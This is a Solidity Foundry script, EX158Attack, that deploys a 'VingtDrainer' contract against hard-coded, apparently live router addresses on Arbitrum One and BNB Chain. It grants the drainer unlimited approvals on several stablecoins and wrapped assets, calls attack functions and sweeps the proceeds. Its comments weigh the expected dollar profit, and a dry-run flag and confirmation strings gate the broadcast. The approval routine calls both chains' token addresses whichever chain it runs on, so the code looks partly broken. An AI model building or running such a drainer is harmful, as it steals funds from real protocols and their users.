// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {VingtDrainer} from "../src/VingtDrainer.sol";

interface Vm158 {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envString(string calldata name) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function addr(uint256 privateKey) external returns (address);
}
interface IERC20Approve158 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

/// @notice EX-158 guarded Foundry broadcast script (Arbitrum One 42161 or BNB Chain 56).
/// VERDICT NO-GO: gross ~$2.747, all-in net ~$2.075 (<$5 threshold). Default DRY_RUN=1 returns
/// after emitting the plan. Broadcast is gated by run.sh (chain id, router codehash, swapTarget,
/// live residual balances, CONFIRM_BROADCAST, ACKNOWLEDGE_NO_GO); PRIVATE_KEY/RPC_URL from env only.
contract EX158Attack {
    Vm158 constant vm = Vm158(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ARB_ROUTER = 0x72A476AB4085228F31562210E9B28D5C21Cb4d2E;
    address constant BSC_ROUTER = 0x0d098EA275531eB2C4d82773A48C31524e035E3B;

    address constant ARB_USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB_WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant ARB_ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant ARB_WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;

    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant BSC_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
    address constant BSC_DAI = 0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BSC_ETH = 0x2170Ed0880ac9A755fd29B2688956BD959F933F8;
    address constant BSC_BTCB = 0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;

    event Plan(address indexed caller, uint256 indexed chainId, address router, address helper, bool dryRun);

    function _approveAll(address helper) internal {
        IERC20Approve158(ARB_USDC).approve(helper, type(uint256).max);
        IERC20Approve158(ARB_WBTC).approve(helper, type(uint256).max);
        IERC20Approve158(ARB_ARB).approve(helper, type(uint256).max);
        IERC20Approve158(ARB_WETH).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_USDT).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_USDC).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_DAI).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_WBNB).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_ETH).approve(helper, type(uint256).max);
        IERC20Approve158(BSC_BTCB).approve(helper, type(uint256).max);
    }

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address caller = pk != 0 ? vm.addr(pk) : address(0);
        uint256 cid = block.chainid;
        address router = cid == 42161 ? ARB_ROUTER : cid == 56 ? BSC_ROUTER : address(0);
        emit Plan(caller, cid, router, address(0), dryRun);
        if (dryRun) return;
        require(pk != 0, "PRIVATE_KEY required");
        require(router != address(0), "chain must be 42161 or 56");
        require(
            keccak256(bytes(vm.envString("ACKNOWLEDGE_NO_GO"))) ==
                keccak256("YES_I_UNDERSTAND_SUB5_USD_EX158_NO_GO"),
            "ACKNOWLEDGE_NO_GO missing"
        );
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) ==
                keccak256("YES_I_UNDERSTAND_EX158_NO_GO"),
            "CONFIRM_BROADCAST missing"
        );
        vm.startBroadcast(pk);
        VingtDrainer driver = new VingtDrainer();
        _approveAll(address(driver));
        if (cid == 42161) {
            driver.attackArb();
            driver.sweep(ARB_USDC);
            driver.sweep(ARB_WETH);
        } else {
            driver.attackBsc();
        }
        vm.stopBroadcast();
    }
}
